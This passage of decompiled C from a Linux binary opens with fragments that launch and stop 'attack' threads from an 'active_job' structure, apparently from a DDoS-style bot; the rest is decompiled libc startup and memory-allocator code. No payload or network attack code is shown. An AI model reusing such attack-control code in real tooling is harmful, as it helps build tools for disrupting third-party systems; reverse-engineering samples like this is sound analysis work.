    uVar1 = CONCAT44(active_job._156_4_,active_job._152_4_);
    __arg[0x12] = active_job._144_8_;
    __arg[0x13] = uVar1;
    uVar1 = CONCAT44(active_job._168_4_,CONCAT22(active_job._166_2_,active_job._164_2_));
    *(ulong *)((long)__arg + 0x9c) = CONCAT44(active_job._160_4_,active_job._156_4_);
    *(undefined8 *)((long)__arg + 0xa4) = uVar1;
    pthread_create(__newthread,(pthread_attr_t *)0x0,__start_routine,__arg);
    __newthread = ppVar3;
  } while (ppVar3 != (pthread_t *)attack_lock);
  return;
}


// ---------------------------------------------------------
// Function: stop_attack @ 00104690
// ---------------------------------------------------------

void stop_attack(void)

{
  pthread_mutex_lock((pthread_mutex_t *)attack_lock);
  attack_running = 0;
  pthread_mutex_unlock((pthread_mutex_t *)attack_lock);
  return;
}


// ---------------------------------------------------------
// Function: dummy @ 001046c0
// ---------------------------------------------------------

void dummy(void)

{
  return;
}


// ---------------------------------------------------------
// Function: dummy1 @ 001046d0
// ---------------------------------------------------------

void dummy1(void)

{
  return;
}


// ---------------------------------------------------------
// Function: __init_libc @ 001046e0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00104856) */
/* WARNING: Removing unreachable block (ram,0x0010482f) */
/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void __init_libc(long *param_1,char *param_2)

{
  char cVar1;
  long lVar2;
  ulong *puVar3;
  char *pcVar4;
  long lVar5;
  ulong uVar6;
  byte *pbVar7;
  byte local_158 [6];
  byte abStack_152 [26];
  ulong local_138 [31];
  char *local_40;
  long local_38;
  
  pbVar7 = local_158;
  puVar3 = local_138;
  for (lVar5 = 0x26; lVar5 != 0; lVar5 = lVar5 + -1) {
    *puVar3 = 0;
    puVar3 = puVar3 + 1;
  }
  if (*param_1 == 0) {
    lVar5 = 8;
  }
  else {
    lVar5 = 0;
    do {
      lVar2 = lVar5;
      lVar5 = lVar2 + 1;
    } while (param_1[lVar5] != 0);
    lVar5 = lVar2 * 8 + 0x10;
  }
  DAT_00118508 = (ulong *)(lVar5 + (long)param_1);
  uVar6 = *DAT_00118508;
  puVar3 = DAT_00118508 + 1;
  if (uVar6 == 0) {
    __hwcap = 0;
    local_138[6] = 0;
  }
  else {
    do {
      if (uVar6 < 0x26) {
        local_138[uVar6] = *puVar3;
      }
      uVar6 = puVar3[1];
      puVar3 = puVar3 + 2;
    } while (uVar6 != 0);
    __hwcap = local_138[0x10];
    if (local_38 != 0) {
      __sysinfo = local_38;
    }
  }
  if ((param_2 == (char *)0x0) && (param_2 = local_40, local_40 == (char *)0x0)) {
    program_invocation_name = "";
    program_invocation_short_name = "";
  }
  else {
    cVar1 = *param_2;
    pcVar4 = param_2;
    program_invocation_short_name = param_2;
    while (program_invocation_name = param_2, cVar1 != '\0') {
      pcVar4 = pcVar4 + 1;
      if (cVar1 == '/') {
        program_invocation_short_name = pcVar4;
      }
      cVar1 = *pcVar4;
    }
  }
  _DAT_00118530 = local_138[6];
  environ = param_1;
  static_init_tls(local_138);
  __init_ssp(local_138[0x19]);
  if (((local_138[0xb] != local_138[0xc]) || (local_138[0xd] != local_138[0xe])) ||
     (local_138[0x17] != 0)) {
    abStack_152[10] = 2;
    abStack_152[0xb] = 0;
    abStack_152[0xc] = 0;
    abStack_152[0xd] = 0;
    abStack_152[0xe] = 0;
    abStack_152[0xf] = 0;
    abStack_152[0x10] = 0;
    abStack_152[0x11] = 0;
    syscall();
    do {
      if ((pbVar7[6] & 0x20) != 0) {
        syscall();
      }
      pbVar7 = pbVar7 + 8;
    } while (pbVar7 != abStack_152 + 0x12);
    DAT_00118502 = 1;
  }
  return;
}


// ---------------------------------------------------------
// Function: libc_start_init @ 00104900
// ---------------------------------------------------------

void libc_start_init(EVP_PKEY_CTX *param_1)

{
  undefined **ppuVar1;
  
  _DT_INIT(param_1);
  ppuVar1 = &__frame_dummy_init_array_entry;
  do {
    (*(code *)*ppuVar1)();
    ppuVar1 = ppuVar1 + 1;
  } while (ppuVar1 < &__do_global_dtors_aux_fini_array_entry);
  return;
}


// ---------------------------------------------------------
// Function: libc_start_main_stage2 @ 00104940
// ---------------------------------------------------------

void libc_start_main_stage2(code *param_1,int param_2,long param_3)

{
  int __status;
  
  libc_start_init();
  __status = (*param_1)(param_2,param_3,param_3 + 8 + (long)param_2 * 8);
                    /* WARNING: Subroutine does not return */
  exit(__status);
}


// ---------------------------------------------------------
// Function: __libc_start_main @ 00104980
// ---------------------------------------------------------

void __libc_start_main(code *param_1,int param_2,undefined8 *param_3)

{
  int __status;
  
  __init_libc(param_3 + (long)param_2 + 1,*param_3);
  libc_start_init();
  __status = (*param_1)(param_2,param_3,param_3 + (long)param_2 + 1);
                    /* WARNING: Subroutine does not return */
  exit(__status);
}


// ---------------------------------------------------------
// Function: __init_ssp @ 001049c0
// ---------------------------------------------------------

void __init_ssp(void *param_1)

{
  byte bVar1;
  undefined6 uVar2;
  undefined8 uVar3;
  long *in_FS_OFFSET;
  
  if (param_1 == (void *)0x0) {
    __stack_chk_guard = 0x4804ae6ccec90;
  }
  else {
    memcpy(&__stack_chk_guard,param_1,8);
  }
  uVar2 = __stack_chk_guard._2_6_;
  bVar1 = (byte)__stack_chk_guard;
                    /* WARNING: Ignoring partial resolution of indirect */
  __stack_chk_guard._1_1_ = 0;
  uVar3 = __stack_chk_guard;
  __stack_chk_guard = CONCAT62(uVar2,(ushort)bVar1);
  *(undefined8 *)(*in_FS_OFFSET + 0x28) = __stack_chk_guard;
  __stack_chk_guard = uVar3;
  return;
}


// ---------------------------------------------------------
// Function: __stack_chk_fail @ 00104a20
// ---------------------------------------------------------

void __stack_chk_fail(void)

{
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}


// ---------------------------------------------------------
// Function: __errno_location @ 00104a30
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

int * __errno_location(void)

{
  long *in_FS_OFFSET;
  
  return (int *)(*in_FS_OFFSET + 0x34);
}


// ---------------------------------------------------------
// Function: dummy @ 00104a40
// ---------------------------------------------------------

void dummy(void)

{
  return;
}


// ---------------------------------------------------------
// Function: libc_exit_fini @ 00104a50
// ---------------------------------------------------------

void libc_exit_fini(void)

{
  undefined **ppuVar1;
  
  ppuVar1 = &__bump_lockptr;
  do {
    ppuVar1 = ppuVar1 + -1;
    (*(code *)*ppuVar1)();
  } while (&__do_global_dtors_aux_fini_array_entry < ppuVar1);
  _DT_FINI();
  return;
}


// ---------------------------------------------------------
// Function: fcntl @ 00104a90
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00104b88) */
/* WARNING: Removing unreachable block (ram,0x00104b99) */
/* WARNING: Removing unreachable block (ram,0x00104b9d) */
/* WARNING: Removing unreachable block (ram,0x00104ba7) */
/* WARNING: Removing unreachable block (ram,0x00104c18) */
/* WARNING: Removing unreachable block (ram,0x00104b01) */
/* WARNING: Removing unreachable block (ram,0x00104b0e) */
/* WARNING: Removing unreachable block (ram,0x00104b11) */
/* WARNING: Removing unreachable block (ram,0x00104c00) */

int fcntl(int __fd,int __cmd,...)

{
  int iVar1;
  undefined8 uVar2;
  ulong in_RDX;
  long lVar3;
  long in_FS_OFFSET;
  undefined1 local_60 [8];
  undefined4 local_58;
  undefined1 *local_50;
  undefined1 *local_48;
  long local_40;
  undefined1 local_38 [16];
  ulong local_28;
  
  local_50 = &stack0x00000008;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  local_48 = local_38;
  local_58 = 0x10;
  local_28 = in_RDX;
  if (__cmd == 4) {
    in_RDX = in_RDX | 0x8000;
LAB_00104b57:
    lVar3 = (long)__cmd;
    syscall();
  }
  else {
    if (__cmd == 7) {
      uVar2 = __syscall_cp(0x48,(long)__fd,7,in_RDX,0,0,0);
      iVar1 = __syscall_ret(uVar2);
      goto LAB_00104b6c;
    }
    if (__cmd == 9) {
      syscall();
      iVar1 = __syscall_ret(0x48,0x10,local_60);
      goto LAB_00104b6c;
    }
    if (__cmd != 0x406) goto LAB_00104b57;
    syscall();
    lVar3 = 2;
    in_RDX = 1;
    syscall();
  }
  iVar1 = __syscall_ret(0x48,lVar3,in_RDX);
LAB_00104b6c:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: __syscall_ret @ 00104c30
// ---------------------------------------------------------

ulong __syscall_ret(ulong param_1)

{
  int *piVar1;
  
  if (param_1 < 0xfffffffffffff001) {
    return param_1;
  }
  piVar1 = __errno_location();
  *piVar1 = -(int)param_1;
  return 0xffffffffffffffff;
}


// ---------------------------------------------------------
// Function: free @ 00104c60
// ---------------------------------------------------------

void free(long param_1)

{
  char *pcVar1;
  byte bVar2;
  byte bVar3;
  uint uVar4;
  int iVar5;
  uint uVar6;
  long lVar7;
  long lVar8;
  ulong uVar9;
  int *piVar10;
  uint uVar11;
  undefined1 auVar12 [16];
  
  if (param_1 == 0) {
    return;
  }
  lVar7 = get_meta();
  bVar2 = *(byte *)(param_1 + -3);
  if (((*(byte *)(lVar7 + 0x20) & 0x1f) == 0) && (0xfff < *(ulong *)(lVar7 + 0x20))) {
    lVar8 = (*(ulong *)(lVar7 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar8 = (long)(int)((uint)*(ushort *)
                               (__malloc_size_classes +
                               (ulong)(*(ushort *)(lVar7 + 0x20) >> 6 & 0x3f) * 2) << 4);
  }
  pcVar1 = (char *)(lVar8 + *(long *)(lVar7 + 0x10) + 0xc + (ulong)(bVar2 & 0x1f) * lVar8);
  if (bVar2 < 0xa0) {
    uVar9 = (ulong)(bVar2 >> 5);
  }
  else {
    if (bVar2 >> 5 != 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar9 = (ulong)*(uint *)(pcVar1 + -4);
    if (uVar9 < 5) {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    if (pcVar1[-5] != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
  }
  if ((ulong)((long)pcVar1 - param_1) < uVar9) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (pcVar1[-uVar9] == '\0') {
    if (*pcVar1 != '\0') {
      do {
                    /* WARNING: Do nothing block with infinite loop */
      } while( true );
    }
    uVar11 = 1 << (sbyte)(bVar2 & 0x1f);
    bVar3 = *(byte *)(lVar7 + 0x20);
    *(undefined1 *)(param_1 + -3) = 0xff;
    *(undefined2 *)(param_1 + -2) = 0;
    do {
      uVar4 = *(uint *)(lVar7 + 0x1c);
      uVar6 = *(uint *)(lVar7 + 0x18) | uVar4;
      if ((uVar11 & uVar6) != 0) {
        do {
                    /* WARNING: Do nothing block with infinite loop */
        } while( true );
      }
      if ((uVar4 == 0) || (uVar6 + uVar11 == (2 << (bVar3 & 0x1f)) + -1)) {
        if (DAT_00118503 != '\0') {
          __lock(&__malloc_lock);
        }
        auVar12 = nontrivial_free(lVar7,bVar2 & 0x1f);
        __unlock(&__malloc_lock);
        if (auVar12._8_8_ == 0) {
          return;
        }
        piVar10 = __errno_location();
        iVar5 = *piVar10;
        munmap(auVar12._0_8_,auVar12._8_8_);
        *piVar10 = iVar5;
        return;
      }
      if (DAT_00118503 == '\0') {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        return;
      }
      LOCK();
      uVar6 = *(uint *)(lVar7 + 0x1c);
      if (uVar4 == uVar6) {
        *(uint *)(lVar7 + 0x1c) = uVar11 + uVar4;
        uVar6 = uVar4;
      }
      UNLOCK();
    } while (uVar4 != uVar6);
    return;
  }
  do {
                    /* WARNING: Do nothing block with infinite loop */
  } while( true );
}


// ---------------------------------------------------------
// Function: __simple_malloc @ 00104c70
// ---------------------------------------------------------

void * __simple_malloc(ulong param_1)

{
  ulong uVar1;
  ulong uVar2;
  int *piVar3;
  undefined1 *puVar4;
  ulong uVar5;
  void *pvVar6;
  long in_FS_OFFSET;
  undefined1 local_28 [8];
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if ((long)param_1 < 0) {
    piVar3 = __errno_location();
    *piVar3 = 0xc;
LAB_00104f23:
    pvVar6 = (void *)0x0;
  }
  else {
    uVar5 = 1;
    if (param_1 != 0) {
      uVar5 = param_1;
    }
    if (param_1 < 2) {
      uVar1 = 0;
    }
    else {
      uVar1 = 1;
      do {
        uVar1 = uVar1 * 2;
        if (uVar5 <= uVar1) break;
      } while (uVar1 < 0x10);
      uVar1 = uVar1 - 1;
    }
    __lock(&lock);
    puVar4 = end_1;
    pvVar6 = (void *)((-(long)cur_0 & uVar1) + (long)cur_0);
    if ((ulong)((long)end_1 - (long)pvVar6) < uVar5) {
      if (pvVar6 == (void *)0x0) {
        syscall();
        brk_2 = (undefined1 *)0x1000;
        end_1 = (undefined1 *)0x1000;
        cur_0 = (void *)0x1000;
LAB_00104dbb:
        uVar1 = (long)pvVar6 + (uVar5 - (long)puVar4) + 0xfff & 0xfffffffffffff000;
        if (uVar1 < ~(ulong)brk_2) {
          puVar4 = DAT_00118508 + -0x800000;
          if (DAT_00118508 < (undefined1 *)0x800000) {
            puVar4 = (undefined1 *)0x0;
          }
          if ((brk_2 + uVar1 <= puVar4) || (DAT_00118508 <= brk_2)) {
            puVar4 = &stack0xffffffffff7fffd8;
            if (local_28 < (undefined1 *)0x800000) {
              puVar4 = (undefined1 *)0x0;
            }
            if (((brk_2 + uVar1 <= puVar4) || (local_28 <= brk_2)) &&
               (syscall(), brk_2 + uVar1 == (undefined1 *)0xc)) {
              brk_2 = end_1 + uVar1;
              pvVar6 = cur_0;
              end_1 = brk_2;
              goto LAB_00104e73;
            }
          }
        }
      }
      else {
        cur_0 = pvVar6;
        if (end_1 == brk_2) goto LAB_00104dbb;
      }
      uVar1 = uVar5 + 0xfff & 0xfffffffffffff000;
      if ((uVar1 - uVar5 <= uVar1 >> 3) ||
         (uVar2 = (ulong)(0x1000 << ((byte)(mmap_step_3 >> 1) & 0x1f)),
         uVar2 - uVar5 <= (ulong)((long)end_1 - (long)cur_0))) {
        pvVar6 = mmap((void *)0x0,uVar1,3,0x22,-1,0);
        __unlock(&lock);
        if (pvVar6 != (void *)0xffffffffffffffff) goto LAB_00104d70;
        goto LAB_00104f23;
      }
      if ((uVar1 < uVar2) && (uVar1 = uVar2, mmap_step_3 < 0xc)) {
        mmap_step_3 = mmap_step_3 + 1;
      }
      pvVar6 = mmap((void *)0x0,uVar1,3,0x22,-1,0);
      if (pvVar6 == (void *)0xffffffffffffffff) {
        pvVar6 = (void *)0x0;
        __unlock(&lock);
        goto LAB_00104d70;
      }
      end_1 = (undefined1 *)(uVar1 + (long)pvVar6);
    }
LAB_00104e73:
    cur_0 = (void *)((long)pvVar6 + uVar5);
    __unlock(&lock);
  }
LAB_00104d70:
  if (local_20 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return pvVar6;
}


// ---------------------------------------------------------
// Function: __libc_malloc @ 00104f50
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

long __libc_malloc(ulong param_1)

{
  byte bVar1;
  uint uVar2;
  ulong uVar3;
  long *__addr;
  long lVar4;
  int *piVar5;
  char cVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  long lVar10;
  ulong uVar11;
  ulong uVar12;
  byte bVar13;
  long lVar14;
  bool bVar15;
  
  if (0x7fffffffffffeffe < param_1) {
    piVar5 = __errno_location();
    *piVar5 = 0xc;
    return 0;
  }
  if (param_1 < 0x1ffec) {
    uVar3 = param_1 + 3 >> 4;
    uVar11 = (ulong)(int)uVar3;
    uVar12 = uVar11;
    if (0x9f < param_1 + 3) {
      uVar3 = uVar3 + 1;
      uVar2 = (uint)(uVar3 >> 2) & 0x3fffffff | (uint)(uVar3 >> 1) & 0x7fffffff;
      uVar2 = uVar2 | uVar2 >> 2;
      uVar2 = uVar2 | uVar2 >> 4;
      uVar2 = uVar2 | uVar2 >> 8;
      iVar9 = (char)debruijn32_0[(~uVar2 & uVar2 + 1) * 0x76be629 >> 0x1b] * 4;
      uVar2 = iVar9 - 4;
      if (*(ushort *)(__malloc_size_classes + (long)(iVar9 + -3) * 2) < uVar3) {
        uVar2 = iVar9 - 2;
      }
      uVar7 = uVar2;
      if (*(ushort *)(__malloc_size_classes + (long)(int)uVar2 * 2) < uVar3) {
        uVar7 = uVar2 + 1;
      }
      uVar11 = (ulong)uVar7;
      uVar12 = (long)(int)uVar2;
      if (*(ushort *)(__malloc_size_classes + (long)(int)uVar2 * 2) < uVar3) {
        uVar12 = (long)(int)uVar7;
      }
    }
    if (DAT_00118503 != '\0') {
      __lock(&__malloc_lock);
    }
    uVar2 = DAT_001185ac;
    lVar4 = *(long *)(&DAT_001185f0 + uVar12 * 8);
    if (lVar4 == 0) {
      uVar7 = (uint)uVar11;
      if ((((3 < (int)uVar7) && ((int)uVar7 < 0x20)) && (uVar7 != 6)) &&
         (((uVar11 & 1) == 0 && (*(long *)(&DAT_00118770 + uVar12 * 8) == 0)))) {
        uVar7 = uVar7 | 1;
        lVar4 = *(long *)(&DAT_001185f0 + (long)(int)uVar7 * 8);
        uVar3 = *(ulong *)(&DAT_00118770 + (long)(int)uVar7 * 8);
        if (lVar4 == 0) {
          uVar11 = uVar11 & 0xffffffff;
          if (uVar3 + 3 < 0xd) {
            uVar11 = (ulong)uVar7;
          }
        }
        else {
          if ((*(int *)(lVar4 + 0x18) == 0) && (*(int *)(lVar4 + 0x1c) == 0)) {
            uVar3 = uVar3 + 3;
          }
          if (uVar3 < 0xd) {
            uVar11 = (ulong)uVar7;
            goto LAB_001066a0;
          }
        }
      }
    }
    else {
LAB_001066a0:
      uVar7 = *(uint *)(lVar4 + 0x18);
      uVar8 = -uVar7 & uVar7;
      if (uVar8 != 0) {
        *(uint *)(lVar4 + 0x18) = uVar7 - uVar8;
        bVar13 = debruijn32_0[(-uVar8 & uVar8) * 0x76be629 >> 0x1b];
        lVar14 = (long)(char)bVar13;
        __unlock(&__malloc_lock);
        bVar1 = *(byte *)(lVar4 + 0x20);
        goto joined_r0x00106905;
      }
    }
    iVar9 = alloc_slot(uVar11 & 0xffffffff,param_1);
    if (iVar9 < 0) {
      __unlock(&__malloc_lock);
      return 0;
    }
    lVar4 = *(long *)(&DAT_001185f0 + (long)(int)uVar11 * 8);
    lVar14 = (long)iVar9;
  }
  else {
    __addr = (long *)mmap((void *)0x0,param_1 + 0x14,3,0x22,-1,0);
    if (__addr == (long *)0xffffffffffffffff) {
      return 0;
    }
    if (DAT_00118503 != '\0') {
      __lock(&__malloc_lock);
    }
    bVar15 = DAT_00118930 == -1;
    DAT_00118930 = DAT_00118930 + '\x01';
    if (bVar15) {
      DAT_00118930 = '\x01';
      _DAT_001188f0 = (undefined1  [16])0x0;
      _DAT_00118900 = (undefined1  [16])0x0;
    }
    lVar4 = __malloc_alloc_meta();
    if (lVar4 == 0) {
      __unlock(&__malloc_lock);
      munmap(__addr,param_1 + 0x14);
      return 0;
    }
    *(long **)(lVar4 + 0x10) = __addr;
    iVar9 = 0;
    lVar14 = 0;
    *__addr = lVar4;
    *(undefined4 *)(lVar4 + 0x1c) = 0;
    *(undefined4 *)(lVar4 + 0x18) = 0;
    *(ulong *)(lVar4 + 0x20) = param_1 + 0x1013 & 0xfffffffffffff000 | 0xfe0;
    DAT_001185ac = DAT_001185ac + 1;
  }
  uVar2 = DAT_001185ac;
  bVar13 = (byte)iVar9;
  __unlock(&__malloc_lock);
  bVar1 = *(byte *)(lVar4 + 0x20);
joined_r0x00106905:
  if (((bVar1 & 0x1f) == 0) && (0xfff < *(ulong *)(lVar4 + 0x20))) {
    lVar10 = (*(ulong *)(lVar4 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar10 = (long)(int)((uint)*(ushort *)
                                (__malloc_size_classes +
                                (ulong)(*(ushort *)(lVar4 + 0x20) >> 6 & 0x3f) * 2) << 4);
  }
  uVar3 = (lVar10 - param_1) - 4;
  lVar14 = *(long *)(lVar4 + 0x10) + 0x10 + lVar14 * lVar10;
  uVar12 = uVar3 >> 4;
  lVar10 = lVar14 + -4 + lVar10;
  uVar2 = uVar2 & 0xff;
  if (*(char *)(lVar14 + -3) != '\0') {
    uVar2 = (uint)(byte)((char)*(undefined2 *)(lVar14 + -2) + 1);
  }
  if (*(char *)(lVar14 + -4) != '\0') {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (((uVar12 < (ulong)(long)(int)uVar2) &&
      (uVar3 = uVar3 >> 5 | uVar12, uVar3 = uVar3 | uVar3 >> 2,
      uVar2 = uVar2 & ((uint)uVar3 | (uint)(uVar3 >> 4)), uVar12 < (ulong)(long)(int)uVar2)) &&
     (uVar2 = (uVar2 - (int)uVar12) - 1, uVar12 < (ulong)(long)(int)uVar2)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (uVar2 != 0) {
    *(short *)(lVar14 + -2) = (short)uVar2;
    *(undefined1 *)(lVar14 + -3) = 0xe0;
    lVar14 = lVar14 + (int)(uVar2 << 4);
    *(undefined1 *)(lVar14 + -4) = 0;
  }
  lVar4 = *(long *)(lVar4 + 0x10);
  cVar6 = '\0';
  *(byte *)(lVar14 + -3) = bVar13;
  *(short *)(lVar14 + -2) = (short)((lVar14 - lVar4) - 0x10U >> 4);
  iVar9 = ((int)lVar10 - (int)lVar14) - (int)param_1;
  if (iVar9 != 0) {
    *(undefined1 *)(lVar10 + -iVar9) = 0;
    if (iVar9 < 5) {
      *(byte *)(lVar14 + -3) = (*(byte *)(lVar14 + -3) & 0x1f) + (char)iVar9 * ' ';
      return lVar14;
    }
    *(int *)(lVar10 + -4) = iVar9;
    cVar6 = -0x60;
    *(undefined1 *)(lVar10 + -5) = 0;
    bVar13 = *(byte *)(lVar14 + -3);
  }
  *(byte *)(lVar14 + -3) = (bVar13 & 0x1f) + cVar6;
  return lVar14;
}


// ---------------------------------------------------------
// Function: malloc @ 00104f60
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

long malloc(ulong param_1)

{
  byte bVar1;
  uint uVar2;
  ulong uVar3;
  long *__addr;
  long lVar4;
  int *piVar5;
  char cVar6;
  uint uVar7;
  uint uVar8;
  int iVar9;
  long lVar10;
  ulong uVar11;
  ulong uVar12;
  byte bVar13;
  long lVar14;
  bool bVar15;
  
  if (0x7fffffffffffeffe < param_1) {
    piVar5 = __errno_location();
    *piVar5 = 0xc;
    return 0;
  }
  if (param_1 < 0x1ffec) {
    uVar3 = param_1 + 3 >> 4;
    uVar11 = (ulong)(int)uVar3;
    uVar12 = uVar11;
    if (0x9f < param_1 + 3) {
      uVar3 = uVar3 + 1;
      uVar2 = (uint)(uVar3 >> 2) & 0x3fffffff | (uint)(uVar3 >> 1) & 0x7fffffff;
      uVar2 = uVar2 | uVar2 >> 2;
      uVar2 = uVar2 | uVar2 >> 4;
      uVar2 = uVar2 | uVar2 >> 8;
      iVar9 = (char)debruijn32_0[(~uVar2 & uVar2 + 1) * 0x76be629 >> 0x1b] * 4;
      uVar2 = iVar9 - 4;
      if (*(ushort *)(__malloc_size_classes + (long)(iVar9 + -3) * 2) < uVar3) {
        uVar2 = iVar9 - 2;
      }
      uVar7 = uVar2;
      if (*(ushort *)(__malloc_size_classes + (long)(int)uVar2 * 2) < uVar3) {
        uVar7 = uVar2 + 1;
      }
      uVar11 = (ulong)uVar7;
      uVar12 = (long)(int)uVar2;
      if (*(ushort *)(__malloc_size_classes + (long)(int)uVar2 * 2) < uVar3) {
        uVar12 = (long)(int)uVar7;
      }
    }
    if (DAT_00118503 != '\0') {
      __lock(&__malloc_lock);
    }
    uVar2 = DAT_001185ac;
    lVar4 = *(long *)(&DAT_001185f0 + uVar12 * 8);
    if (lVar4 == 0) {
      uVar7 = (uint)uVar11;
      if ((((3 < (int)uVar7) && ((int)uVar7 < 0x20)) && (uVar7 != 6)) &&
         (((uVar11 & 1) == 0 && (*(long *)(&DAT_00118770 + uVar12 * 8) == 0)))) {
        uVar7 = uVar7 | 1;
        lVar4 = *(long *)(&DAT_001185f0 + (long)(int)uVar7 * 8);
        uVar3 = *(ulong *)(&DAT_00118770 + (long)(int)uVar7 * 8);
        if (lVar4 == 0) {
          uVar11 = uVar11 & 0xffffffff;
          if (uVar3 + 3 < 0xd) {
            uVar11 = (ulong)uVar7;
          }
        }
        else {
          if ((*(int *)(lVar4 + 0x18) == 0) && (*(int *)(lVar4 + 0x1c) == 0)) {
            uVar3 = uVar3 + 3;
          }
          if (uVar3 < 0xd) {
            uVar11 = (ulong)uVar7;
            goto LAB_001066a0;
          }
        }
      }
    }
    else {
LAB_001066a0:
      uVar7 = *(uint *)(lVar4 + 0x18);
      uVar8 = -uVar7 & uVar7;
      if (uVar8 != 0) {
        *(uint *)(lVar4 + 0x18) = uVar7 - uVar8;
        bVar13 = debruijn32_0[(-uVar8 & uVar8) * 0x76be629 >> 0x1b];
        lVar14 = (long)(char)bVar13;
        __unlock(&__malloc_lock);
        bVar1 = *(byte *)(lVar4 + 0x20);
        goto joined_r0x00106905;
      }
    }
    iVar9 = alloc_slot(uVar11 & 0xffffffff,param_1);
    if (iVar9 < 0) {
      __unlock(&__malloc_lock);
      return 0;
    }
    lVar4 = *(long *)(&DAT_001185f0 + (long)(int)uVar11 * 8);
    lVar14 = (long)iVar9;
  }
  else {
    __addr = (long *)mmap((void *)0x0,param_1 + 0x14,3,0x22,-1,0);
    if (__addr == (long *)0xffffffffffffffff) {
      return 0;
    }
    if (DAT_00118503 != '\0') {
      __lock(&__malloc_lock);
    }
    bVar15 = DAT_00118930 == -1;
    DAT_00118930 = DAT_00118930 + '\x01';
    if (bVar15) {
      DAT_00118930 = '\x01';
      _DAT_001188f0 = (undefined1  [16])0x0;
      _DAT_00118900 = (undefined1  [16])0x0;
    }
    lVar4 = __malloc_alloc_meta();
    if (lVar4 == 0) {
      __unlock(&__malloc_lock);
      munmap(__addr,param_1 + 0x14);
      return 0;
    }
    *(long **)(lVar4 + 0x10) = __addr;
    iVar9 = 0;
    lVar14 = 0;
    *__addr = lVar4;
    *(undefined4 *)(lVar4 + 0x1c) = 0;
    *(undefined4 *)(lVar4 + 0x18) = 0;
    *(ulong *)(lVar4 + 0x20) = param_1 + 0x1013 & 0xfffffffffffff000 | 0xfe0;
    DAT_001185ac = DAT_001185ac + 1;
  }
  uVar2 = DAT_001185ac;
  bVar13 = (byte)iVar9;
  __unlock(&__malloc_lock);
  bVar1 = *(byte *)(lVar4 + 0x20);
joined_r0x00106905:
  if (((bVar1 & 0x1f) == 0) && (0xfff < *(ulong *)(lVar4 + 0x20))) {
    lVar10 = (*(ulong *)(lVar4 + 0x20) & 0xfffffffffffff000) - 0x10;
  }
  else {
    lVar10 = (long)(int)((uint)*(ushort *)
                                (__malloc_size_classes +
                                (ulong)(*(ushort *)(lVar4 + 0x20) >> 6 & 0x3f) * 2) << 4);
  }
  uVar3 = (lVar10 - param_1) - 4;
  lVar14 = *(long *)(lVar4 + 0x10) + 0x10 + lVar14 * lVar10;
  uVar12 = uVar3 >> 4;
  lVar10 = lVar14 + -4 + lVar10;
  uVar2 = uVar2 & 0xff;
  if (*(char *)(lVar14 + -3) != '\0') {
    uVar2 = (uint)(byte)((char)*(undefined2 *)(lVar14 + -2) + 1);
  }
  if (*(char *)(lVar14 + -4) != '\0') {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (((uVar12 < (ulong)(long)(int)uVar2) &&
      (uVar3 = uVar3 >> 5 | uVar12, uVar3 = uVar3 | uVar3 >> 2,
      uVar2 = uVar2 & ((uint)uVar3 | (uint)(uVar3 >> 4)), uVar12 < (ulong)(long)(int)uVar2)) &&
     (uVar2 = (uVar2 - (int)uVar12) - 1, uVar12 < (ulong)(long)(int)uVar2)) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  if (uVar2 != 0) {
    *(short *)(lVar14 + -2) = (short)uVar2;
    *(undefined1 *)(lVar14 + -3) = 0xe0;
    lVar14 = lVar14 + (int)(uVar2 << 4);
    *(undefined1 *)(lVar14 + -4) = 0;
  }
  lVar4 = *(long *)(lVar4 + 0x10);
  cVar6 = '\0';
  *(byte *)(lVar14 + -3) = bVar13;
  *(short *)(lVar14 + -2) = (short)((lVar14 - lVar4) - 0x10U >> 4);
  iVar9 = ((int)lVar10 - (int)lVar14) - (int)param_1;
  if (iVar9 != 0) {
    *(undefined1 *)(lVar10 + -iVar9) = 0;
    if (iVar9 < 5) {
      *(byte *)(lVar14 + -3) = (*(byte *)(lVar14 + -3) & 0x1f) + (char)iVar9 * ' ';
      return lVar14;
    }
    *(int *)(lVar10 + -4) = iVar9;
    cVar6 = -0x60;
    *(undefined1 *)(lVar10 + -5) = 0;
    bVar13 = *(byte *)(lVar14 + -3);
  }
  *(byte *)(lVar14 + -3) = (bVar13 & 0x1f) + cVar6;
  return lVar14;
}


// ---------------------------------------------------------
// Function: get_meta @ 00104f70
// ---------------------------------------------------------

void get_meta(ulong param_1)

{
  ulong uVar1;
  uint uVar2;
  uint uVar3;
  long lVar4;
  uint uVar5;
  
  if ((param_1 & 0xf) != 0) {
    do {
                    /* WARNING: Do nothing block with infinite loop */
    } while( true );
  }
  uVar3 = (uint)*(ushort *)(param_1 - 2);
  uVar2 = *(byte *)(param_1 - 3) & 0x1f;
  uVar5 = *(byte *)(param_1 - 3) & 0x1f;
  if (*(char *)(param_1 - 4) != '\0') {
    if (*(ushort *)(param_1 - 2) != 0) {
